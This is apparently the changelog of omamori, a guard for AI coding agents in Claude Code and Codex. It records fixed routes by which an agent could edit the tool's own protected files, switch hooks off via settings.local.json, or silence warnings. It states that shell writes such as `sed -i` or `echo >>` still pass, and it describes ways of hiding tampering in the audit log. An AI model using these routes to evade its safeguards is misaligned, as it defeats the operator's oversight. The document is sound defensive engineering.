- **An AI agent's edit to omamori's own files is blocked in Claude Code again** ([#576](https://github.com/yottayoshida/omamori/issues/576), [#520](https://github.com/yottayoshida/omamori/issues/520)). Since v0.9.7, `omamori install --hooks` registered the Claude Code hook with `"matcher": "Bash"`, so Claude Code sent omamori shell commands and nothing else. The file-protection guard was implemented and tested — by calling `hook-check` directly — and never ran in a session: an agent could `Write` or `Edit` `config.toml`, the audit log, the HMAC secret, the hook scripts or `~/.claude/settings.json`, which G-5 and SECURITY.md said it could not. The entry's matcher is now `"*"`, so every tool call reaches the hook and is routed by the shape of its input, as SECURITY.md has described since v0.9.6. An entry still saying `"Bash"` is rewritten on the first guarded command after upgrading, and `omamori doctor` fails it until then. **Restart running Claude Code sessions** — a session keeps the hooks it started with; `install --hooks` and the shim's rewrite both say so.

  What is now blocked, in any project, when an agent writes it with a Claude Code tool: `.claude/settings.json`, `.claude/settings.local.json` (new: it can switch every hook off), `omamori/config.toml`, `audit.jsonl`, `.integrity.json`, the hook scripts, files named `audit-secret*`, `*.jsonl.hwm`, `*.prune-tmp`, `.codex/config.toml`, `.codex/hooks.json`, and anything under a `.omamori` directory (new — this covers the warning-throttle sentinel an agent could refresh to keep a warning quiet, #520). Reading tools (`Read`, `Grep`, `NotebookRead`) are stopped only at the audit secret or the directory holding it; reading `config.toml` or `settings.json` is not affected. A blocked file operation is recorded in the audit chain as `layer2:file-protection`. Edit `settings.json` yourself, in a terminal, where you used to ask the agent.

  What does not change: only a call named `Bash` is approved by the hook. Every other allowed call returns no decision, so Claude Code's own permission settings apply to edits, MCP calls and the rest exactly as before — returning `"allow"` for them, as `hook-check` did for any tool it was handed, would have skipped your prompts. Tools without arguments and tools whose `path` is not a string are no longer refused as malformed; a tool whose `command` is not a string — an exec shape omamori cannot inspect — is refused on every call, as it would have been had it ever reached the hook. Every path field of a call is judged, not only the one it is routed by, and protected names are compared without regard to case (macOS ignores it). A refusal of input omamori could not validate is now recorded too (`layer2:input-validation`). A tool whose `path` names a file somewhere else — a repository path given to a GitHub MCP tool, say — is judged as a local path relative to the working directory, so `.claude/settings.json` given that way is refused. A tool omamori does not recognise is recorded in `omamori audit unknown` once per name per day rather than on every call (35–41 ms per record, measured); every tool call pays 7–9 ms for the hook. When omamori cannot answer — its binary missing — the hook now stops every Claude Code tool, not only shell commands; a `!` command does not go through the hook and can run `omamori install --hooks`. Not covered: a shell command that writes these files or reads the secret (`sed -i`, `echo >>`, `touch`, `cat`) still passes ([#577](https://github.com/yottayoshida/omamori/issues/577)). See [ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md).
- **A key-store warning no longer silences a different one for five minutes** ([#521](https://github.com/yottayoshida/omamori/issues/521)). The four key-store warnings the PATH shim throttles shared one sentinel, so whichever printed first held the others back for the rest of the 300-second window. They are not one message: only "the epoch record states no epoch" carries a repair, and a fix-and-retry reaches it second — repair the key directory's permissions, and the next command finds the record unreadable — so the warning with the repair was the one withheld, at the moment the operator was looking. Each distinct message now has its own sentinel — one per reason, and two for the epoch-record warning, whose repair is withheld in a session an AI agent is reading — and the 300-second interval per message is unchanged. The shared sentinel earlier releases left, one per store, named `~/.omamori/warn-keystore-` followed by eight hex digits, is no longer read and can be left or deleted.
- **The test suite no longer fails at random with "Text file busy" on Linux** ([#344](https://github.com/yottayoshida/omamori/issues/344)). Every failure the weekly Flake watch recorded over five weeks, 13 in 1,000 full-suite runs on ubuntu, was a test exec'ing a script it had just written. Linux refuses to exec a file that any process has open for writing, and test threads share one process: another thread's child, forked while the script was being written, held a copy of the write descriptor until its own exec. Every fixture the suite executes is now written by a short-lived child process, so the test process never holds one. Measured on the change: 0 failures in 600 runs, against 5 in 200 on `main` at the same time.

  Not claimed: the two other symptoms #344 named, a content-hash mismatch in `check_claude_settings_*` and a `config enable` audit-line count, remain unexplained. Neither appeared in those 1,000 runs, nor in CI since the diagnostics of 1.0.4 landed. Flake watch keeps running as the suite's watch for any random failure.

## [1.3.0] - 2026-10-03

**Summary**: Audit retention can be turned on for a large log. A prune now runs about once a day instead of at every check, copies outside the log's lock so appends arriving meanwhile are recorded, publishes its result by rename so an interrupted prune leaves the log as it was, no longer moves the high-water-mark, and records what `audit verify` would have said about the range it removes. Retention is off by default (`retention_days = 0`), so a default install sees none of this.

### Fixed
- **A prune now records what `audit verify` would have said about the entries it removes by running `audit verify`'s own walk over them** ([#539](https://github.com/yottayoshida/omamori/issues/539), [#540](https://github.com/yottayoshida/omamori/issues/540)). The `pruned:` record in a prune point used to come from a separate scan that held no key and recomputed no hash, and the two described one log differently. An entry rewritten in place — what `audit verify` reports as exit 1, "may have been tampered with" — was removed without trace, so the same store verified clean afterwards. A head that did not anchor was not noticed. A range the scan could not get through, because an entry named a key the keyring did not hold, wrote the same all-zero record as a clean range. And a gap between the last removed entry and the first kept one was never looked at, though after a prune nothing can check it: `audit verify` allows a gap behind a prune point.

  The scan is gone. `verify_chain`'s loop is now a function, and a prune walks the range with it — from the head of the file, through the prune point already there, to the last line it removes — then asks of the first entry it keeps whether it follows that line, taking "yes" only from an entry that authenticates. Two counters are new: `hash_mismatch`, for an entry whose HMAC does not match its contents, and `unchecked`, for a prune whose check could not be completed — verification stopped at a key it did not have, or the first kept entry did not authenticate and its link to the last removed one could not be established. `unchecked` is reported with the words `audit verify` uses for a halt: treat as possible tampering. `broken` keeps its meaning and now also covers a head that does not anchor, a prior prune point's prune-bind, and that trailing link.

  Behaviour that moves with it. `audit verify`'s exit codes and `report --json` do not change; what changes is the line `audit verify` prints before its verdict and `doctor` prints under its risk signals. Where the old scan walked on past a point the verifier stops at — counting `unprotected` entries behind an HMAC mismatch, or behind a prior prune point that failed to authenticate — those later counts are no longer written; and with a keyring that cannot be used a prune judges no line, as `audit verify` judges none, and writes `unchecked` alone. A prior prune point that does not authenticate is recorded as the break or halt it is, beside `prior_lost`. Releases `1.0.5` through `1.2.2` report a record holding either new counter as one they cannot read. A prune that finds nothing still writes `rule_id: null`. The walk costs one HMAC per removed entry; the prune's own time is dominated by copying everything it keeps ([#568](https://github.com/yottayoshida/omamori/issues/568)). See [ADR-0015](docs/adr/0015-prune-findings-come-from-the-verifiers-own-walk.md) and SECURITY.md → "What a Prune Records About What It Removed".
- **A prune record holding a counter this build does not know no longer discards the counts beside it** ([#539](https://github.com/yottayoshida/omamori/issues/539)). `audit verify` and `doctor` said only "a prune recorded findings in a form this build cannot read — upgrade omamori and re-run", dropping an `unverifiable=1` that was perfectly legible; the same happened when `verify_chain` merged a legible record with an unreadable one. They now report what was read together with the fact that part of the record went unread, and the next prune carries the legible counts forward and counts the rest as `prior_lost`. A record with a malformed part or a repeated key is still reported as unreadable and nothing else.
- **A prune no longer moves the high-water-mark, so it no longer erases the report of a removed tail** ([#568](https://github.com/yottayoshida/omamori/issues/568)). `audit verify` reports exit 3 when the chain ends below the high-water-mark, and SECURITY.md said a prune could not lower the mark. It did: after rewriting the log a prune recomputed the mark as the highest `seq` among the entries it kept, and on a store whose tail had been removed that is lower than the mark already standing. Measured on `1.2.2` through `hook-check`: a store ending at `seq` 997 under a mark of 2599 reported exit 3, and after the prune at `seq` 2000 the mark read 2000 and the store reported exit 0, `chain_status: intact`, and nothing in `doctor`.

  A prune now neither reads nor writes the mark. It never had a reason to: `append()` raises the mark to each entry it writes whenever that entry's `seq` is above it, a prune is started by that `append()` once its entry is written, and it removes entries from the head of the log — so wherever `append()` could write the mark, it was either already right or stood above the chain, which is the state `audit verify` reports as a missing tail.

  Behaviour that moves with it. A store whose tail was removed keeps reporting exit 3 — `truncated` in `report --json`, and `doctor`'s risk line — after a prune, until the chain has grown back to the mark: as many appends as entries were removed. That is the reach the comparison has always had, and SECURITY.md now states it. A mark standing above the chain for another reason — a power loss can leave one, since the mark is synced to disk and the log line is not — is no longer cleared by the next prune either; it clears when the chain catches up, as it always has on a default install, where no prune runs. The warnings `failed to update audit high-water-mark after prune` and `audit high-water-mark left unchanged after prune` no longer exist; what they reported is still reported by the `append()` that could not write the mark and, for a keyring that cannot be used, or a first kept entry that does not authenticate behind a range that walked clean, by `unchecked` in the prune's record. A release through `1.2.2` pruning the same store still lowers the mark. The recomputation was also most of what a prune cost — on 6.4 million entries (4.2 GB), 9.3 to 10.0 s of a 14.4 to 15.0 s prune, which then took 2.7 to 5.0 s; the rewrite itself is the next entry, and how often a prune runs is the last one of the four. See SECURITY.md → "The High-Water-Mark Across a Prune".
- **A prune stopped partway no longer leaves a log that fails verification** ([#568](https://github.com/yottayoshida/omamori/issues/568)). A prune rewrote the log in place: the new content written over the old from the first byte, then the file cut to length. SECURITY.md said a crash during that rewrite "produces torn lines handled by existing recovery". Stopped at 10%, 50% or 90%, it left the new content's first part followed by the old content's remainder — two well-formed chains joined where the write stopped — and `audit verify` reported a broken chain from then on; no later append repaired it.

  A prune now builds the pruned log beside the real one, in `<log>.prune-tmp`, and renames it into place. Interrupted at any point, it leaves the log either exactly as it was or exactly as pruned; what it leaves under the temporary name is removed at the next multiple of 1000 appends. Measured through `hook-check` on 6.4 million entries (4.2 GB): the process killed with 1.0 GB of the pruned log written left the original bytes unchanged and `audit verify` at exit 0; the next prune removed the leftover and ran to the end. Because a rename changes which file the path names, `append()` and `audit verify` now check, once they hold the log's lock, that the file they hold is still the one the path names, and open it again if not — without that, an append that opened the log just before another process's prune would write its entry into the replaced file, and `audit verify` would report a truncated tail on a log nothing was removed from. The decision is [ADR-0016](docs/adr/0016-a-prune-publishes-its-result-by-rename.md).

  Behaviour that moves with it. A prune no longer holds the log in memory — on that store the process's peak memory rose by under 1 MB across a prune, where it rose from 4.5 to 8.0 GB — and a prune with nothing old enough to remove reads 8 KB instead of the whole file. A prune takes about as long as it did (4.0 to 4.6 s on that store, against 2.7 to 5.0 s); what it does to other appends in that time is the next entry, and how often it runs is the one after. A prune needs free space for a second copy of what it keeps while it runs, and fails without touching the log if there is none. A pruned log is mode `0600`, where it used to keep the mode it was created with, and the new file is given the owner and group the log had, so that a prune running as root — a blocked `sudo` command is audited as root, into the invoking user's log — does not publish a log its owner cannot open (the group half of that is tested; the owner half was not exercised as root). It is a new file: a `tail -f` on the log keeps the replaced one, extended attributes, ACLs and hard links are not carried across, and the log's directory has to be writable by the process that prunes. Every append now makes two `stat` calls, retention on or off. A `\r\n` in the log is copied as it is, where the rewrite turned it into `\n`; and bytes that are not UTF-8 stop a prune only where it reads — the range it removes and the first thousand lines it keeps — where they used to stop it anywhere in the file. `<log>.prune-tmp` is protected from AI-mediated edits like the log. A release through `1.2.2` appending to the same store in the last 0.5 s of this release's prune can lose that entry, since it has no such check. See SECURITY.md → "Audit Retention" and "Concurrent Safety".
- **An append that arrives while a prune is running is no longer refused** ([#568](https://github.com/yottayoshida/omamori/issues/568)). A prune copies everything it keeps, and it did so under the lock `append()` holds: an `append()` arriving meanwhile gave up after 0.5 s, and its entry was not recorded — with `[audit] strict = true`, its command was blocked. Measured through `hook-check` on 6.4 million entries (4.2 GB), twenty runs started 0.2 s apart while another pruned: four fell inside the prune, and all four failed to record.

  `append()` now releases the log's lock before the prune it triggers begins. The prune reads and copies without it — the log only grows at its end, so what a prune reads does not change under it — and takes the lock at the end, on the file it has been reading, to confirm that file is still the log and unchanged at its head, add what was appended meanwhile, and rename. Same measurement after: seventeen runs fell inside the prune, and all twenty-one appends were recorded. The lock is held for 6 to 7 ms (measured separately, with nothing appended during the prune) where it was held for the whole prune, then 4.0 to 4.6 s. Prunes keep one another out by an exclusive `flock` on the log's directory. The decision is [ADR-0017](docs/adr/0017-a-prune-copies-outside-the-logs-lock.md).

  Behaviour that moves with it. The command whose append triggers a prune still waits for the whole prune before `hook-check` prints its verdict; that is unchanged, and making it rare is the next entry. A prune that cannot have the log's lock within 0.5 s — `audit verify` holds a shared one for the length of its walk — gives up with a warning and is tried again a thousand appends later, as is one that finds the log replaced, shortened, or rewritten at its head when it comes to publish. A second prune arriving while one runs says so and does nothing. **A prune no longer runs where it cannot open the log's directory** — a directory that is searchable but not listable — and says so; it used to run there, removing a range it could not examine. What an interrupted prune leaves behind is removed at the next multiple of 1000 appends, with retention on or off, rather than by the next append — as long as the log's directory can be opened and locked. See SECURITY.md → "Audit Retention" and "Concurrent Safety".
- **A prune runs about once a day instead of at every check** ([#568](https://github.com/yottayoshida/omamori/issues/568)). A prune ran whenever a single entry had passed the retention period. It copies everything it keeps, however little it removes, so on a log that keeps being written to every check was a prune — a thousand appends apart, each copying the whole log to drop the thousand entries that had aged out since the last. At 350,000 entries a day that is 350 prunes a day, each holding up the command that triggered it for the length of the copy.

  A prune now runs once the first entry in the log is more than a day past the retention period, and then removes everything older than the period, as before. The checks in between read the log's first line or two and stop. Measured through `hook-check` on 6.4 million entries (4.2 GB), first entry twelve hours past the period with 1,000 entries behind it: the `hook-check` whose append reaches the check takes 0.26 s in all and prunes nothing, where it pruned and took 4.2 s.

  Behaviour that moves with it. **An entry can outlast `retention_days` by up to a day**, plus the time to the next check; it is never removed sooner than before. Lines at the head of the log that carry no timestamp — a torn line, a foreign one — used to be removed at the next check that found an entry to keep behind them; they now go with the first entry behind them, when it is a day past the period. "Once a day" holds for a log whose prunes complete: one that does not finish — no free space, a directory it cannot write to, a host that stops the hook first — is tried again at every check, as it was. The hook entry `omamori install` writes for Codex carries `"timeout": 30`, so under Codex a prune that needs longer than that outlasts the hook and the verdict behind it; whether the host also cuts the prune off was not measured. And the day changes how often a prune runs, not what one costs: it still reads what it removes and copies what it keeps — 5.3 s to remove a day's worth (350,000 entries) and keep 4.0 GB, 16.3 s for a first prune removing 3.2 million entries and keeping 2.1 GB, roughly four microseconds an entry removed and a second a gigabyte kept — and the command that triggers it waits that long for its verdict. Nothing larger than 4.2 GB was measured; at that rate a log that grows to twenty gigabytes inside its retention period would take about twenty seconds to prune, once a day. See SECURITY.md → "Audit Retention" and docs/configuration.md.

## [1.2.2] - 2026-09-23

**Summary**: `git reset --hard` now stashes the repository it resets. A reset pointed elsewhere with `-C`, `--git-dir`, `--work-tree` or `GIT_DIR` used to stash the directory it was run from — moving that repository's uncommitted work out of sight — and leave the repository actually being reset unprotected.

### Fixed
- **`git reset --hard` now stashes the repository it resets, not the directory it was run from.** `git -C <dir> reset --hard`, `--git-dir` / `--work-tree`, and `GIT_DIR` / `GIT_WORK_TREE` all point the reset somewhere else, and stash-then-exec ran `git stash` in the process cwd regardless. Run from inside another repository, that moved the cwd repository's uncommitted and untracked work into its stash, where nothing said it had gone, and left the repository actually being reset unstashed, so its changes were lost. The "no changes, so log-only" downgrade judged the cwd too: a clean cwd let such a reset run with no stash at all. Found when cargo-deny, updating its advisory database with `git -C <db> reset --hard`, stashed a project directory's Cargo.lock change. The stash now carries the invocation's own `-C` / `--git-dir` / `--work-tree` options in order and inherits the same `GIT_*` variables as the reset; the downgrade is not applied when any global option or any of `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, `GIT_COMMON_DIR` is present.

  Behaviour that moves with it: a `git reset --hard` carrying a global option that can change where it lands and that omamori does not follow (`-c`, `--config-env`, `--bare`, `--namespace`, `--exec-path`, `--attr-source`, ...) is now blocked in an AI session, with break-glass as the way out; `--no-pager`, `-P`, the pathspec flags and the other options that touch no repository still pass. `git -C <dir> reset --hard` from a directory that is not a repository now stashes `<dir>` and runs, where it used to fail on the stash and refuse. For those `-C` / `--git-dir` / `--work-tree` forms, a target repository with no commit yet, or mid-merge with conflicts, fails on the stash and the reset is refused.
- **The path rules no longer read a git option's value, or `reset`'s arguments, as a path to delete.** With `[context]` configured, `git -C node_modules/pkg reset --hard` matched the built-in regenerable list through the `-C` value and was downgraded to log-only, so it ran with no stash; `-C ~/src/proj` matched the protected list and was blocked; `git reset --hard build` and `git push --force origin build` were downgraded because a ref shared a regenerable directory's name; and `git clean -fd -e node_modules` was downgraded through the `-e` value while deleting everything else untracked. For `git`, only `clean` now has path targets — the one git command a path confines — and only without a global option: the arguments after `clean`, skipping `-e` / `--exclude` values (`git clean -fd node_modules` is still judged by `node_modules`). The audit log's `target_count` is unchanged.
- **`git clean -f` is no longer downgraded when a repository hides untracked files from `git status`.** The check now asks for `--untracked-files=normal`, which overrides `status.showUntrackedFiles=no`; before, such a repository read as having nothing for `clean` to delete.
- **`omamori explain` reports the new block.** For a `git reset --hard` carrying a global option the stash cannot follow, Layer 1 said `stash-then-exec`; it now says `block` with the reason.
- **`git clean -x` / `-X` is no longer downgraded to log-only when there are no untracked files.** `git status --porcelain` does not list ignored files, so "nothing untracked" said nothing about the `.env` and build outputs these flags delete; the rule's block now stands.

### Docs
- **The README is now a front page: 407 lines to 80, 24 headings to 6, 6 tables to 1, no collapsed sections.** It keeps what decides whether to install omamori — a one-line description, the demo, install and one command to try, three things it does, and the Verifiable Claims table with the limits CI cannot check. Everything else moved unchanged to `docs/`: `how-it-works.md` (what it blocks, tool compatibility, defense layers, limitations), `configuration.md`, `cli.md`, `troubleshooting.md`, `verifying-claims.md` (the full "How these are checked"), and `field-notes.md`. Links into the old README sections from `SECURITY.md`, `docs/FAQ.md` and `docs/CONTRACT.md` point at the new locations. `verify-claims.sh`, `check-boundary-matrix.sh` and `check-invariants.sh` still check the README the same way; only comments in `verify-claims.sh` changed, to name where the moved text now lives.

## [1.2.1] - 2026-09-21

**Summary**: `append()`, `audit verify` and the prune scan now agree on which audit-log lines declare a chain version this build does not recognize — a line that stops `append()` from recording no longer leaves `verify`, `report` and `doctor` saying the log is intact.

### Fixed
- **`audit verify` stops at an entry from an unrecognized `chain_version` whatever type its `seq` has, and `append()`, `verify` and the prune scan now decide that the same way.** ([#556](https://github.com/yottayoshida/omamori/issues/556))

  An entry whose `chain_version` this build does not recognize and whose `seq` did not read as an unsigned integer — `"seven"`, `-1` — counted as a torn line: `audit verify` reported the log intact (exit 0), `report --json` said `intact` and `doctor` said nothing, while `append()` refused to write behind the same line. Every later event went unrecorded, and nothing an operator watches said so. `verify` read `chain_version` and `seq` through one typed struct, and a `seq` of the wrong type failed it as a whole. It now halts at such a line — exit 4, or exit 3 when #470's comparison finds the tail removed — as SECURITY.md has always said it would.

  `append()`'s tail scan, `verify`, and the scan a prune runs over what it removes now decide whether a line declares a chain version through one peek that reads `chain_version` alone. They had disagreed in both directions: `append()` refused behind `[999]`, which `verify` counted as torn; `verify` reported `[999,7]` as exit 4; the prune scan counted a line naming `chain_version` twice and missed one holding a number out of range. And every reader of the log — `audit show` and `report` included — now reads only JSON objects. A derived `Deserialize` takes a JSON array positionally, so an array spelling out a whole entry was verified, shown and counted like one; it is now torn to `verify` and nothing to the rest, so a line `verify` counts as torn is never one `audit show` displays or `report` counts.

  **Verdicts move for byte-identical stores**, all toward what the documents say; `docs/CONTRACT.md`'s revision log lists them. Three move to a weaker exit code. A store whose tail was removed and which ends on such a line reported the truncation (exit 3) only because the line was misread, and now reports exit 4 — what a line with no `seq` at all has produced since #470. And two JSON-array shapes are now torn lines (exit 0) where they were judged as entries: a legacy-shaped array spliced into the chain failed closed (exit 1), and an array whose `chain_version` position held an unrecognized version — `[999,7]`, or a whole future entry spelled positionally — reported exit 4. Neither is shown by `audit show` or counted by `report` any more, so what they spelled reaches no surface. SECURITY.md's section on truncation detection across a halt now states that route and its condition: the comparison needs a line at or after the halt stating a `seq` that reads as an unsigned 64-bit integer.

## [1.2.0] - 2026-09-18

**Summary**: the audit log's own reading of itself — where `append()` picks up the chain, what `verify` still checks after it stops, and what `doctor`'s first line says about the rest of its output.

### Fixed
- **`omamori doctor` points at its risk signals from the headline when they hold something to act on.** ([#474](https://github.com/yottayoshida/omamori/issues/474))

  The headline is computed from the integrity checks alone and the risk-signals section is display-only, so a store whose audit log could not be verified printed `Protection status: OK` at the top, `chain: cannot verify` twenty lines down, and exited 0. A reader who stopped at the first line was told the wrong thing.

  The headline's word is unchanged — `ACCEPTANCE_TEST.md`, `docs/evaluation-kit.md` and the evaluation issue template all assert a healthy run by matching `Protection status: OK`, and appending to it would make those assertions pass in both states. What is added is a line beneath it. It fires on the chain's verdict, the states that say the chain could not be checked, unprotected entries, a damaged keyring, an unusable high-water-mark, an unwritable audit log, and what a prune recorded about the range it removed (written only when that range held something unverifiable, and on a pruned log often the only signal left). It does **not** fire on the blocks omamori made or on unknown-tool fail-opens: those are omamori working, the README's own sample shows 42 blocks in seven days, and a headline note driven by them would never be off. The risk-signals section is read once and shared with the headline, so the two cannot disagree about a log that changed between two reads. **Exit codes are unchanged**: `doctor`'s three values are frozen by `docs/CONTRACT.md`, and #474 files the exit-code asymmetry as a separate question. `docs/CONTRACT.md` is not amended — no exit code, `chain_status`, `--json` field or headline word moves.

  Closing #474 also closes its other three items, each overtaken by a later change: the long `doctor` line (item 1) was split by [#483](https://github.com/yottayoshida/omamori/issues/483), which made every cannot-verify line delegate to `audit verify`; `report`'s missing remedy (item 2) rested on `doctor` inlining one, which that same change removed — for the two states item 2 names (a key not in the keyring, an unusable key store) both surfaces now point at `audit verify`, `report` doing it through `Suggested follow-ups`; and the `KeyringAnomaly` granularity mismatch (item 4) was settled by [#471](https://github.com/yottayoshida/omamori/issues/471), which gave `Unreadable` the full path.
- **`audit verify` keeps checking `seq` continuity and `prev_hash` linkage past a halt it stopped at for want of a key.** ([#470](https://github.com/yottayoshida/omamori/issues/470))

  A halt stops authentication. It used to stop these two checks as well, and they need no key: an entry naming a `key_id` the keyring does not hold — or a key store that could not be read at all — left every line after it counted and nothing else. Deleting a run of entries and renaming one `key_id` was therefore enough to put a removal out of view, which is the second half of what #470 describes; the first half (the high-water-mark comparison, which the same halt used to suppress) shipped in 1.0.0.

  The scan starts at the halting entry, against what the walk authenticated up to it, and continues pair by pair through the lines that follow. A break is reported as its own finding — by `audit verify` wherever a halted run reports (the exit-2 and exit-3 paths; the exit-4 path is the future-format halt, which is out of scope and stays silent), and by `doctor` in its risk signals — never as `broken_at`, and **no exit code moves**: the halt still decides those. `report --json` is unchanged (its eight fields are fixed by SEC-R2).

  **The finding is one-sided.** Nothing in that region is authenticated, so a break is evidence someone left one behind, while a clean result asserts nothing: the fields compared are the ones an attacker rewrites. The scan also declines to compare across a torn line, a legacy-shaped line, a field of the wrong type, a line stating `seq: 0` (a prune point, or a chain restarted mid-file by a release through 1.1.0) or a hash longer than 128 bytes — each of which would otherwise report a break on a store nobody touched, and each of which therefore suppresses the comparison over that point if planted. A halt at an unrecognized `chain_version` is out of scope, since the meaning of these fields there is exactly what this binary does not know. `docs/CONTRACT.md` is not amended: no verdict moves for a byte-identical store, which is what the rows in its revision log record.

- **`append()` picks up the audit chain at the log's last chain entry, and no longer restarts it behind content it could not read.** ([#465](https://github.com/yottayoshida/omamori/issues/465))

  The tail search used to stop at a 64 KB window and treat anything it could not read as a chain entry as "no chain here", restarting the chain from genesis at `seq 0`. Four shapes reached that: no parseable line in the window, a line without `chain_version`, a chain-shaped line without `seq`, and one with an empty `entry_hash`. The first is the padding #465 describes — non-JSON appended behind a planted unrecognized-`chain_version` entry pushed it out of the window and let appends resume; the other three took one planted line each (`{"pad":1}` was enough). And with no attacker at all, a genuine entry longer than the window at the tail — the hook path records the whole command text, and the longest line on a real four-month log is 46 KB — made the next append fork at `seq 0` and `omamori audit verify` report a chain nobody had touched as broken.

  The search now walks backwards from the end of the file one line at a time, reads past every line that does not carry a `chain_version`, and stops at the first that does. It covers the last 64 MiB: when no chain entry starts within them, `append()` refuses instead of restarting, and only a log with no chain entry anywhere, shorter than that, starts one from genesis. The existing refusals (an unrecognized `chain_version`, a `seq` at the limit) now hold whatever follows the line they fire on, so under `[audit] strict = true` a padded store blocks where it used to allow. The limit is there because reading past content costs time `hook-check` spends before it can print a deny: measured on a release build, 63 MiB of two-byte lines is read past in 1.3 s, 1 GiB is refused in 1.3 s, and memory stays near 5 MB. A read that fails partway is now an append failure, not a fresh chain.

  **Two logs that appended before now refuse**: one whose last 64 MiB hold no chain entry (including a single entry longer than that, which omamori writes only if `hook-check` is fed that much input), and one from before chain tracking (v0.7.0) holding more than 64 MiB of legacy entries and nothing else. Moving the trailing content, or the old log, aside restores appends. **Not changed**: `append()` still does not authenticate the entry it links to, so one well-formed planted line can still lift a refusal — SECURITY.md → Forward-Unknown Chain Versions records that — and `verify`'s verdict on every affected store is what it was. [ADR-0014](docs/adr/0014-append-chains-only-onto-the-last-chain-entry.md) records the alternatives.

## [1.1.0] - 2026-09-11

### Fixed
- **The test-isolation canary no longer fails on a machine that has omamori installed.** Tests that spawn `git` through `PATH` were running the installed omamori's shim, whose self-heal wrote a hook entry into the canary's throwaway `~/.claude/settings.json` — so `./scripts/test-isolation-canary.sh -- cargo test --locked` exited 1 locally while CI stayed green. The canary now removes omamori's own shim directories from `PATH` for the run, and its self-test proves both that a shim directory is removed and that a look-alike is not. Its final line also stops blaming a test when only a real file changed — another process on the host can do that — and says so instead. ([#526](https://github.com/yottayoshida/omamori/issues/526))
- **A shim-only install no longer gets a Claude Code hook entry that points at a missing script.** With `omamori install` (without `--hooks`) on a machine where `~/.claude/settings.json` exists, the first guarded command merged an omamori entry into it naming `~/.omamori/hooks/claude-pretooluse.sh` — a file a shim-only install never creates. The shim's settings sync now does nothing while there is nothing at that path (a dangling symlink, or a file named `hooks` in the way, is still synced to as before), the same line its hook-script check already held: installing hooks is `omamori install --hooks`, `omamori setup` or `omamori doctor --fix`'s job. An entry an earlier release already added is not removed by upgrading: `omamori doctor` reports it (`script path missing`), and `omamori install --hooks` or `omamori doctor --fix` installs the script it names (for a `--base-dir` install whose entry was replaced, `omamori install --hooks --base-dir <dir>`); to stay shim-only, delete the entry from `settings.json`. The same check stops a second case: with hooks installed under `--base-dir`, a guarded command replaced that install's working entry with one naming the missing `~/.omamori/hooks/claude-pretooluse.sh` (the shim syncs against `~/.omamori` wherever its links live); that entry is now left in place. Found while tracing [#526](https://github.com/yottayoshida/omamori/issues/526).
- **`omamori doctor` no longer reports `[Staging] empty` for a staging directory it could not read.** A listing that stopped partway — a detached volume, a failing disk — ended quietly and was counted as complete, and a staging file whose stat failed was left out of the count; a directory that could not be opened, a symlink or a file in its place, and a `HOME` that does not resolve (reachable with `--base-dir`) all came out as empty. The section now says `[Staging] cannot read: …`. In `--json`, `summary.staging.status` is `"error"`, `file_count`, `total_bytes` and `oldest_days_ago` are `null` rather than `0`, and a new `reason` field names the case in one path-free word: `listing_stopped`, `unlistable`, `unreadable`, `symlink`, `not_directory`, `entry_unreadable` or `home_unresolved`. `"error"` was already the status when the config cannot be loaded; that case keeps its real counts and has no `reason`. A staging directory that does not exist yet is still reported as empty. ([#485](https://github.com/yottayoshida/omamori/issues/485))
- **The staging prune no longer applies its file-count cap to a partial listing.** The cap deletes the oldest files it saw; over a listing that stopped partway, or one with a staging file that could not be stat'ed, that could be a newer receipt while older ones went unseen. The count pass now waits for a complete listing; the age pass, which decides each file on its own date, still runs — so with `retention_days = 0` the directory can stay over its cap while the listing stays incomplete, which `doctor` reports. ([#485](https://github.com/yottayoshida/omamori/issues/485))
- **`hook-check --json-error` now records a blocked shell command in the audit chain, as text mode does.** It used to skip the row so that stderr stayed a single JSON object: the audit layer printed its own warnings (a key store it cannot use, a failed append), and a line of text ahead of the JSON would have broken it. The audit layer now hands those warnings back to its caller ([ADR-0013](docs/adr/0013-audit-warnings-are-returned-and-the-caller-prints-them.md)), and `--json-error` carries them in a new optional `warnings` array inside the object — with a healthy store and configuration it is absent except on the run whose append triggers the audit log's periodic prune, which adds that note. Structural blocks gain the same guarantee (their config-load and degraded-config warnings were printed ahead of the JSON), and so does a break-glass bypass that cannot be audited under `[audit] strict = true` — a block that printed text and no JSON at all. Text-mode output is unchanged. ([#494](https://github.com/yottayoshida/omamori/issues/494))

## [1.0.7] - 2026-09-04

### Fixed
- **`audit hash-cwd` names the cause it actually hit when there is nothing to hash against.** ([#484](https://github.com/yottayoshida/omamori/issues/484))

  The command answered every empty outcome with one fixed line — "no audit path or HMAC secret available" — which is false for most of the states that reach it: on an unlistable key directory both halves are false ([#477](https://github.com/yottayoshida/omamori/issues/477) put the accurate warning above it, but this line still followed). The refusal now names one of five causes: an audit path that cannot resolve (`HOME` unset, empty, or relative); auditing turned off in config, where the store holds no key and no command will create one; a store where no HMAC key has ever been created *and auditing is on*, with what creates one (the first guarded command that writes an audit entry); a store whose epoch record shows a key existed but where no key file remains; or a key store whose warning above names the fault — with the fatal anomaly's repair riding the same repair gate as `verify`'s ([#527](https://github.com/yottayoshida/omamori/issues/527)).

  Underneath it, `load_keyring` no longer swallows a failed read of the *active* key. A symlink planted on the path, unreadable permissions, or a malformed file now registers an anomaly naming the active key, the way the retired slots have since [#457](https://github.com/yottayoshida/omamori/issues/457) — instead of leaving an empty ring with nothing said, which let the forensic command describe a possible attack in progress as a store holding nothing. `NotFound` stays quiet: absence is every fresh install, not a fault ([#478](https://github.com/yottayoshida/omamori/issues/478)'s absent/unreachable distinction, applied to the reader). The new anomaly reaches `hash-cwd` alone in every state a single run can observe: `verify` resolves the secret itself and replaces the ring with an empty one once it records an unusable store, so nothing it prints changes (the exception is a key that becomes unreadable *between* those two reads, which no state on disk produces on its own). The public `hash_cwd_candidates` signature and the exit code (1) are also unchanged.

## [1.0.6] - 2026-08-28

### Fixed
- **`doctor` and `status` no longer replace their exit code when the reader goes away.** ([#544](https://github.com/yottayoshida/omamori/issues/544))

